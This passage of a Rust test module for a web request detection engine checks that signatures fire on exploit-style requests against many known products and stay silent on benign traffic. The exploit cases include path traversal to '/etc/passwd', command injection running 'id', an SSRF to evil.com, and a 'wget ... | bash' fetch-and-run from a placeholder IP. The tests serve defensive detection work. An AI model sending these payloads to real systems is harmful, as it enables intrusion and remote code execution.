                "/dashboard",
                &[(
                    "x-middleware-subrequest",
                    "middleware:middleware:middleware:middleware:middleware",
                )],
                "",
            ),
            ("vp-edge-001", "GET", "/vpn/../vpns/cfg/smb.conf", &[], ""),
            (
                "vp-edge-002",
                "GET",
                "/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession",
                &[],
                "",
            ),
            (
                "vp-edge-003",
                "PUT",
                "/api/v2/cmdb/system/admin/admin",
                &[
                    ("user-agent", "Report Runner"),
                    (
                        "forwarded",
                        "for=\"[127.0.0.1]:8000\";by=\"[127.0.0.1]:9000\";",
                    ),
                ],
                "{}",
            ),
            (
                "vp-edge-004",
                "POST",
                "/mgmt/tm/util/bash",
                &[("content-type", "application/json")],
                r#"{"command":"run","utilCmdArgs":"-c id"}"#,
            ),
            (
                "vp-edge-005",
                "GET",
                "/api/v1/totp/user-backup-code/../../system/system-information",
                &[],
                "",
            ),
            (
                "vp-edge-006",
                "POST",
                "/ssl-vpn/hipreport.esp",
                &[(
                    "cookie",
                    "SESSID=/../../../opt/panlogs/tmp/device_telemetry/minute/x",
                )],
                "",
            ),
            (
                "vp-edge-007",
                "POST",
                "/ui/vropspluginui/rest/services/uploadova",
                &[],
                "x",
            ),
            (
                "vp-edge-008",
                "GET",
                "/catalog-portal/ui/oauth/verify?error=&deviceUdid=%24%7B%22freemarker.template.utility.Execute%22%3Fnew%28%29%28%22id%22%29%7D",
                &[],
                "",
            ),
            (
                "vp-edge-009",
                "POST",
                "/moveitisapi/moveitisapi.dll?action=m2",
                &[("x-silock-transaction", "folder_add_by_path")],
                "",
            ),
            (
                "vp-edge-010",
                "GET",
                "/autodiscover/autodiscover.json?@evil.com/mapi/nspi/?&Email=autodiscover/autodiscover.json%3F@evil.com",
                &[],
                "",
            ),
            (
                "vp-edge-011",
                "POST",
                "/ecp/y.js",
                &[(
                    "cookie",
                    "X-AnonResource=true; X-AnonResource-Backend=localhost/ecp/default.flt?~3; X-BEResource=localhost/owa/auth/logon.aspx?~3",
                )],
                "",
            ),
            (
                "vp-apache-001",
                "GET",
                "/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh",
                &[],
                "",
            ),
            (
                "vp-apache-002",
                "GET",
                "/?unix:AAAAAAAAAAAAAAAA|http://internal/",
                &[],
                "",
            ),
            ("vp-java-006", "GET", "/actuator/heapdump", &[], ""),
            ("vp-java-006", "GET", "/actuator;a=1/heapdump", &[], ""),
            (
                "vp-php-005",
                "GET",
                "/_fragment?_path=_controller%3Dsystem%26command%3Did&_hash=abc",
                &[],
                "",
            ),
            (
                "vp-node-002",
                "GET",
                "/@fs/etc/passwd?import&raw??",
                &[],
                "",
            ),
            (
                "vp-bitrix-001",
                "POST",
                "/bitrix/tools/vote/uf.php?attachId[ENTITY_TYPE]=CFileUploader&attachId[ENTITY_ID][events][onFileIsStarted][]=CAllAgent&attachId[MODULE_ID]=vote&action=vote",
                &[],
                "",
            ),
            ("vp-bitrix-002", "GET", "/restore.php", &[], ""),
            (
                "vp-bitrix-003",
                "GET",
                "/bitrix/php_interface/dbconn.php",
                &[],
                "",
            ),
            (
                "vp-devops-001",
                "GET",
                "/public/plugins/alertlist/..%2f..%2f..%2f..%2fetc%2fpasswd",
                &[],
                "",
            ),
            (
                "vp-devops-002",
                "GET",
                "/geoserver/wfs?service=WFS&request=GetPropertyValue&typeNames=sf:archsites&valueReference=exec(java.lang.Runtime.getRuntime(),'id')",
                &[],
                "",
            ),
            (
                "vp-web-001",
                "GET",
                "/",
                &[("x-original-url", "/admin")],
                "",
            ),
            ("vp-web-002", "GET", "/", &[("x-rewrite-url", "/admin")], ""),
            (
                "vp-node-003",
                "POST",
                "/",
                &[
                    ("next-action", "x"),
                    ("content-type", "multipart/form-data; boundary=b"),
                ],
                "--b\r\nContent-Disposition: form-data; name=\"0\"\r\n\r\n{\"then\":\"$1:__proto__:then\",\"status\":\"resolved_model\",\"reason\":-1}\r\n--b--\r\n",
            ),
            (
                "vp-node-004",
                "GET",
                "/@id/__vite-browser-external:fs%22);process.exit()//",
                &[],
                "",
            ),
            (
                "vp-dotnet-001",
                "GET",
                "/(X(A))/kIn8:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub",
                &[],
                "",
            ),
            ("vp-dotnet-002", "GET", "/default.aspx%E2%80%A8x", &[], ""),
            ("vp-dotnet-003", "GET", "/", &[("x-nemesiis", "1")], ""),
            (
                "vp-sp-001",
                "POST",
                "/_layouts/15/ToolPane.aspx?DisplayMode=Edit&a=/ToolPane.aspx",
                &[("referer", "/_layouts/SignOut.aspx"), FORM],
                "MSOTlPn_Uri=x&MSOTlPn_DWP=y",
            ),
            ("vp-sp-002", "GET", "/_layouts/15/spinstall0.aspx", &[], ""),
            (
                "vp-sp-003",
                "POST",
                "/_trust/default.aspx",
                &[FORM],
                "wa=wsignin1.0&wresult=%3Ct%3ARequestSecurityTokenResponse%3E%3CSecurityContextToken%3EAAEAAAD%2F%2F%2F%2F%2FAQAAAA%3C%2FSecurityContextToken%3E",
            ),
            (
                "vp-py-001",
                "POST",
                "/api/v1/validate/code",
                &[("content-type", "application/json")],
                r#"{"code":"@exec(\"import os;os.system('id')\")\ndef foo():\n  pass"}"#,
            ),
            (
                "vp-py-002",
                "POST",
                "/api/jobs/",
                &[("content-type", "application/json")],
                r#"{"entrypoint":"wget -qO- http://203.0.113.9/x.sh | bash"}"#,
            ),
            (
                "vp-py-003",
                "GET",
                "/console?__debugger__=yes&cmd=__import__('os').popen('id').read()&frm=0&s=abc",
                &[],
                "",
            ),
            (
                "vp-py-004",
                "POST",
                "/ajax-api/2.0/mlflow/model-versions/create",
                &[("content-type", "application/json")],
                r#"{"name":"m","source":"file:///etc/"}"#,
            ),
        ];
        let mut seen = std::collections::HashSet::new();
        for (id, m, uri, h, body) in cases {
            let got = hits(&e, m, uri, h, body);
            assert!(got.iter().any(|g| g == id), "{id}: {m} {uri} -> {got:?}");
            seen.insert(*id);
        }
        // Every signature has an exploit case.
        for s in SIGS {
            assert!(seen.contains(s.id), "no exploit case for {}", s.id);
        }
        // Ordinary traffic to the same products.
        let benign: &[Benign] = &[
            (
                "POST",
                "/login",
                &[FORM],
                "username=alice&password=s3cret&remember=on",
            ),
            (
                "POST",
                "/api/items",
                &[("content-type", "application/json")],
                r#"{"name":"widget","class":"premium","module":"a"}"#,
            ),
            ("GET", "/display/SPACE/Home?pageId=123", &[], ""),
            ("GET", "/login.action?os_destination=%2Fdashboard", &[], ""),
            (
                "POST",
                "/pages/createpage-entervariables.action",
                &[FORM],
                "queryString=project+plan&spaceKey=OPS",
            ),
            ("GET", "/wp-admin/admin-ajax.php?action=heartbeat", &[], ""),
            (
                "POST",
                "/xmlrpc.php",
                &[("content-type", "text/xml")],
                "<?xml version=\"1.0\"?><methodCall><methodName>wp.getUsersBlogs</methodName></methodCall>",
            ),
            (
                "POST",
                "/user/register",
                &[FORM],
                "form_id=user_register_form&mail=a%40b.c&name=alice",
            ),
            ("GET", "/_next/static/chunks/main.js", &[], ""),
            ("GET", "/remote/login?lang=en", &[], ""),
            (
                "GET",
                "/api/v2/cmdb/system/admin",
                &[("user-agent", "Mozilla/5.0")],
                "",
            ),
            (
                "POST",
                "/ssl-vpn/hipreport.esp",
                &[("cookie", "SESSID=ab12cd34; lang=en")],
                "",
            ),
            (
                "GET",
                "/autodiscover/autodiscover.json?Email=user%40example.com&Protocol=ActiveSync",
                &[],
                "",
            ),
            ("GET", "/cgi-bin/status.cgi?x=1", &[], ""),
            ("GET", "/index.php?s=products&page=2", &[], ""),
            ("GET", "/search?q=price+%24%7Bamount%7D", &[], ""),
            ("GET", "/actuator/health", &[], ""),
            ("GET", "/@fs/home/dev/app/src/main.ts?v=3f2a1b", &[], ""),
            (
                "GET",
                "/bitrix/rk.php?goto=https%3A%2F%2Fpartner.example.uz%2F",
                &[],
                "",
            ),
            (
                "GET",
                "/bitrix/redirect.php?event1=news&goto=%2Fnews%2F",
                &[],
                "",
            ),
            (
                "POST",
                "/bitrix/tools/vote/uf.php?action=vote",
                &[FORM],
                "vote_id=3&answer=7",
            ),
            ("GET", "/bitrix/templates/main/styles.css", &[], ""),
            (
                "GET",
                "/public/plugins/grafana-piechart-panel/img/logo.svg",
                &[],
                "",
            ),
            (
                "GET",
                "/geoserver/wms?service=WMS&request=GetMap&layers=topp:states",
                &[],
                "",
            ),
            ("GET", "/restore-password", &[], ""),
            (
                "POST",
                "/",
                &[
                    ("next-action", "7f3a9c"),
                    ("content-type", "text/plain;charset=UTF-8"),
                ],
                "[\"$K1\",{\"name\":\"Ali\"}]",
            ),
            ("GET", "/@id/__vite-browser-external:fs", &[], ""),
            (
                "GET",
                "/@id/__vite-optional-peer-dep:@vue/compiler-sfc:vite",
                &[],
                "",
            ),
            ("GET", "/(S(abcdefghij0123456789))/default.aspx", &[], ""),
            ("GET", "/blog/%E2%80%9Cquoted%E2%80%9D-title", &[], ""),
            (
                "POST",
                "/_layouts/15/ToolPane.aspx?DisplayMode=Edit",
                &[("referer", "/sites/team/SitePages/Home.aspx"), FORM],
                "MSOTlPn_Uri=x",
            ),
            (
                "POST",
                "/_trust/default.aspx",
                &[FORM],
                "wa=wsignin1.0&wresult=%3Ct%3ARequestSecurityTokenResponse%3E%3Csaml%3AAssertion%3E%3C%2Fsaml%3AAssertion%3E",
            ),
            (
                "POST",
                "/api/v1/validate/code",
                &[("content-type", "application/json")],
                r#"{"code":"from langflow.custom import Component\nclass C(Component):\n    display_name = 'Echo'"}"#,
            ),
            (
                "POST",
                "/api/jobs/",
                &[("content-type", "application/json")],
                r#"{"entrypoint":"python train.py --epochs 3","runtime_env":{"working_dir":"./"}}"#,
            ),
            (
                "GET",
                "/console?__debugger__=yes&cmd=resource&f=style.css",
                &[],
                "",
            ),
            (
                "POST",
                "/ajax-api/2.0/mlflow/model-versions/create",
                &[("content-type", "application/json")],
                r#"{"name":"m","source":"s3://models/m/1","run_id":"abc"}"#,
            ),
        ];
        for (m, uri, h, body) in benign {
            let got = hits(&e, m, uri, h, body);
            assert!(got.is_empty(), "{m} {uri} -> {got:?}");
        }
    }

    #[test]
    fn route_packs_replace_the_global_list() {
        let cfg = crate::config::Config::parse(concat!(
            "[server]\nupstream = \"http://a:1\"\n[detect]\npacks = [\"edge\"]\n",
            "[[route]]\nhosts = [\"sp.test\"]\nupstream = \"http://b:1\"\npacks = [\"sharepoint\"]\n",
            "[[route]]\nhosts = [\"*.off.test\"]\nupstream = \"http://c:1\"\npacks = []\n",
            "[[route]]\nhosts = [\"plain.test\"]\nupstream = \"http://d:1\"\n",
        ))
        .unwrap();
        let e = Engine::for_config(&cfg);
        let shell = "/_layouts/15/spinstall0.aspx";
        let f5 = "/mgmt/tm/util/bash";
        let on = |host: &str, uri: &str| hits(&e, "POST", uri, &[("host", host)], "{}");
        assert_eq!(on("SP.test:443", shell), ["vp-sp-002"]);
        assert!(on("sp.test", f5).is_empty());
        assert!(on("a.off.test", f5).is_empty());
        assert_eq!(on("plain.test", f5), ["vp-edge-004"]);
        assert_eq!(on("other.test", f5), ["vp-edge-004"]);
        assert!(on("other.test", shell).is_empty());
        assert!(
            crate::config::Config::parse(
                "[server]\nupstream = \"http://a:1\"\n[[route]]\nhosts = [\"x\"]\nupstream = \"http://b:1\"\npacks = [\"nope\"]\n"
            )
            .is_err()
        );
    }

    #[test]
    fn packs_are_off_unless_listed() {
        let off = engine(&[]);
        assert!(hits(&off, "POST", "/mgmt/tm/util/bash", &[], "{}").is_empty());
        let edge = engine(&["edge"]);
        assert_eq!(
            hits(&edge, "POST", "/mgmt/tm/util/bash", &[], "{}"),
            ["vp-edge-004"]
        );
        assert!(hits(&edge, "POST", "/_ignition/execute-solution", &[], "{}").is_empty());
    }

    #[test]
    fn exclusions_and_disabled_rules_cover_pack_ids() {
        let e = Engine::new(&DetectConfig {
            packs: vec!["edge".into()],
            exclusion: vec![crate::detect::Exclusion {
                paths: vec!["/mgmt/*".into()],
                rules: vec!["vp-edge-*".into()],
                ..Default::default()
            }],
            ..Default::default()
        });
        assert!(hits(&e, "POST", "/mgmt/tm/util/bash", &[], "{}").is_empty());
        let e = Engine::new(&DetectConfig {
            packs: vec!["edge".into()],
            disabled_rules: vec!["vp-edge-004".into()],
            ..Default::default()
        });
        assert!(hits(&e, "POST", "/mgmt/tm/util/bash", &[], "{}").is_empty());
        let cat = e.catalog();
        let r = cat.iter().find(|r| r.id == "vp-edge-004").unwrap();
        assert!(!r.enabled);
        assert_eq!(r.cve.as_deref(), Some("CVE-2022-1388"));
        assert!(cat.iter().find(|r| r.id == "vp-edge-001").unwrap().enabled);
    }
}
